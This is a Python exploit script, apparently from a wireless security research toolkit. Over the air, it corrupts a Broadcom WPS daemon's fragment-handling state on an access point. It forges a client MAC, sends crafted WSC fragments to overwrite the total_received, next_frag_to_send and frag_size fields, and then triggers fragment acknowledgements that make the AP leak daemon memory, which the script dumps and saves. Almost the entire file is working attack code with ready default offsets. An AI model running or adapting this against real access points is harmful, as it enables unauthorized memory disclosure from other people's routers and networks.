#!/usr/bin/env python3
"""Calibration infoleak: partial-overwrite next_frag_to_send's low byte, then FACK
the AP into sending the WPS state memory back as a fragment.

Uses the arbitrary-write-by-total_received primitive:
  stage 1  copy to total_received = next_frag_off + 3
  stage 2  1 byte -> low byte of next_frag_to_send
  stage 3  4 bytes -> frag_size
  stage 4  WPS_FRAG_ACK -> sendNextFrag reads from the adjusted pointer

Default offsets match the confirmed 2013 source layout (send_data 0x838).
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_captures import sink  # noqa: E402
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

FRAG_MAX = 1398


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} op={ev.eap.wsc_opcode}"
    return "event"


def is_fack(ev) -> bool:
    return bool(ev and ev.eap is not None and ev.eap.wsc_opcode == M.WSC_FRAG_ACK)


def next_id(ev) -> int:
    return ev.eap.eap_id


async def await_fack(transport, expected_id: int, wait: float):
    """The first FACK at or past the expected EAP id; skips stale retransmissions."""
    deadline = time.monotonic() + wait
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if is_fack(ev) and ev.eap.eap_code == M.EAP_REQUEST \
                and not ev.eap.raw_wsc_attrs and ev.eap.eap_id == (expected_id & 0xFF):
            return ev
    return None


async def await_leak(transport, wait: float, min_id: int = -1):
    """The first EAP frame carrying WPS attributes after the triggering FACK.

    sendNextFrag() copies the header from msg_to_send, which still holds the
    FRAG_ACK the daemon just sent, so the leak frame itself goes out with
    opcode 0x06. A real FACK has no attributes; key on that, not the opcode.
    """
    deadline = time.monotonic() + wait
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is not None and ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.raw_wsc_attrs and ev.eap.eap_id == ((min_id + 1) & 0xFF):
            return ev
    return None


def hexdump(data: bytes) -> None:
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        hexpart = " ".join(f"{b:02x}" for b in chunk)
        text = "".join(chr(b) if 32 <= b < 127 else "." for b in chunk)
        print(f"  {i:04x}  {hexpart:<47}  {text}")


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    if args.card:
        match = [i for i in ifaces if args.card.lower() in f"{i.name} {i.description}".lower()]
        if not match:
            print(f"[-] no card matches {args.card!r}")
            return 1
        iface = match[0]

    next_frag = args.next_frag_offset
    total_recv = args.total_received_offset
    frag_size_off = args.frag_size_offset
    if frag_size_off != next_frag + 4:
        print("[-] frag_size must immediately follow next_frag")
        return 1
    if not 0 <= args.low_byte <= 0xFF:
        print("[-] low byte must be between 0 and 255")
        return 1
    print(f"[*] target {args.bssid}  ssid={args.ssid!r}  ch={args.channel}")
    print(f"[*] offsets total_received=0x{total_recv:x} next_frag=0x{next_frag:x} "
          f"frag_size=0x{frag_size_off:x}")
    print(f"[*] low byte -> 0x{args.low_byte:02x}  frag_size -> 0x{args.frag_size_value:x}")

    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake_mac = await iface.set_fake_mac(args.mac or None, bssid)
    if fake_mac is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake_mac)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        _identity_id, wsc_id, early = await enter_wps(transport, send)
        if early is not None:
            print(f"[-] WPS ended early: {describe(early)}")
            return 1
        if wsc_id is None:
            print("[-] no WSC_START")
            return 1
        eap_id = wsc_id
        print(f"[*] WPS entered, eap id {eap_id}")

        # Stage 1: copy to total_received = next_frag + 3.
        desired = next_frag + 3
        total_payload_len = next_frag - 14
        first_len = min(FRAG_MAX, total_payload_len)
        rest_len = total_payload_len - first_len
        if not 0 < rest_len <= FRAG_MAX:
            print("[-] calibration requires exactly two nonempty WPS fragments")
            return 1
        value = desired - rest_len
        payload = bytearray(b"\x41" * total_payload_len)
        field_index = total_recv - 14
        if field_index < 0 or field_index + 4 > len(payload):
            print("[-] total_received offset not reachable by this payload")
            return 1
        if args.pattern == "counter":
            for index in range(0, len(payload) - 3, 4):
                payload[index:index + 4] = _u32(index // 4)
        payload[field_index:field_index + 4] = _u32(value)
        print(f"[*] stage1 payload {total_payload_len} = {first_len}+{rest_len}, "
              f"total_received<-0x{value:x} then +{rest_len} = 0x{desired:x}")

        await send(_wsc(eap_id, bytes(payload[:first_len]), declared=0xFFFF, mf=True))
        ev = await await_fack(transport, eap_id + 1, args.wait)
        print(f"[*] stage1 frag1: {describe(ev)}")
        if not is_fack(ev):
            return 1
        await send(_wsc(next_id(ev), bytes(payload[first_len:]), mf=True))
        ev = await await_fack(transport, next_id(ev) + 1, args.wait)
        print(f"[*] stage1 frag2: {describe(ev)}")
        if not is_fack(ev):
            return 1

        # Stage 2: in ONE copy, the low byte of next_frag and the whole frag_size.
        # Splitting these flips FRAGMENTING first and the next WPS_MSG is ignored.
        combined = bytes([args.low_byte]) + _u32(args.frag_size_value)
        sent_id = next_id(ev)
        await send(_wsc(sent_id, combined, mf=True))
        ev = await await_fack(transport, sent_id + 1, args.wait)
        print(f"[*] stage2 next_frag low byte + frag_size: {describe(ev)}")
        if not is_fack(ev):
            return 1

        # Stage 3: FACK -> sendNextFrag from the adjusted pointer. Each FACK
        # advances the pointer by eap_frag_threshold and sends one fragment;
        # chain them to walk the window forward.
        sent_id = next_id(ev)
        leaks = []
        for i in range(args.leak_frames):
            transport.drain()
            await send(_wsc(sent_id, b"", opcode=M.WSC_FRAG_ACK))
            lev = await await_leak(transport, args.wait, min_id=sent_id)
            print(f"[*] stage3 leak {i + 1}/{args.leak_frames}: {describe(lev)}")
            if lev is None or lev.eap is None:
                break
            data = bytes(lev.eap.raw_wsc_attrs)
            print(f"[=] leak {i + 1}: {len(data)} bytes, eap id {lev.eap.eap_id}")
            hexdump(data[: args.hexdump])
            leaks.append(data)
            sent_id = lev.eap.eap_id
        if not leaks:
            return 1
        out = sink(f"leak-{int(time.time())}.bin")
        out.write_bytes(b"".join(leaks))
        print(f"[=] saved {len(leaks)} frame(s) to {out}")
        return 0 if len(leaks) == args.leak_frames else 1
    except asyncio.TimeoutError:
        print("[-] calibration timed out")
        return 1
    except Exception as exc:
        logging.exception("calibration failed")
        print(f"[-] calibration failed: {exc}")
        return 1
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--card", default="")
    parser.add_argument("--mac", default="", help="reuse a forged STA MAC across runs")
    parser.add_argument("--next-frag-offset", type=lambda s: int(s, 0), default=0x808)
    parser.add_argument("--total-received-offset", type=lambda s: int(s, 0), default=0x804)
    parser.add_argument("--frag-size-offset", type=lambda s: int(s, 0), default=0x80C)
    parser.add_argument("--low-byte", type=lambda s: int(s, 0), default=0x00)
    parser.add_argument("--frag-size-value", type=lambda s: int(s, 0), default=0x4000)
    parser.add_argument("--wait", type=float, default=4.0)
    parser.add_argument("--leak-frames", type=int, default=1,
                        help="number of FACK-driven leak fragments to collect")
    parser.add_argument("--hexdump", type=int, default=512)
    parser.add_argument("--pattern", choices=["fill", "counter"], default="fill",
                        help="payload filler; counter writes its own index per dword")
    args = parser.parse_args()
    if args.leak_frames < 1:
        parser.error("--leak-frames must be at least 1")
    if args.hexdump < 0:
        parser.error("--hexdump must be nonnegative")
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
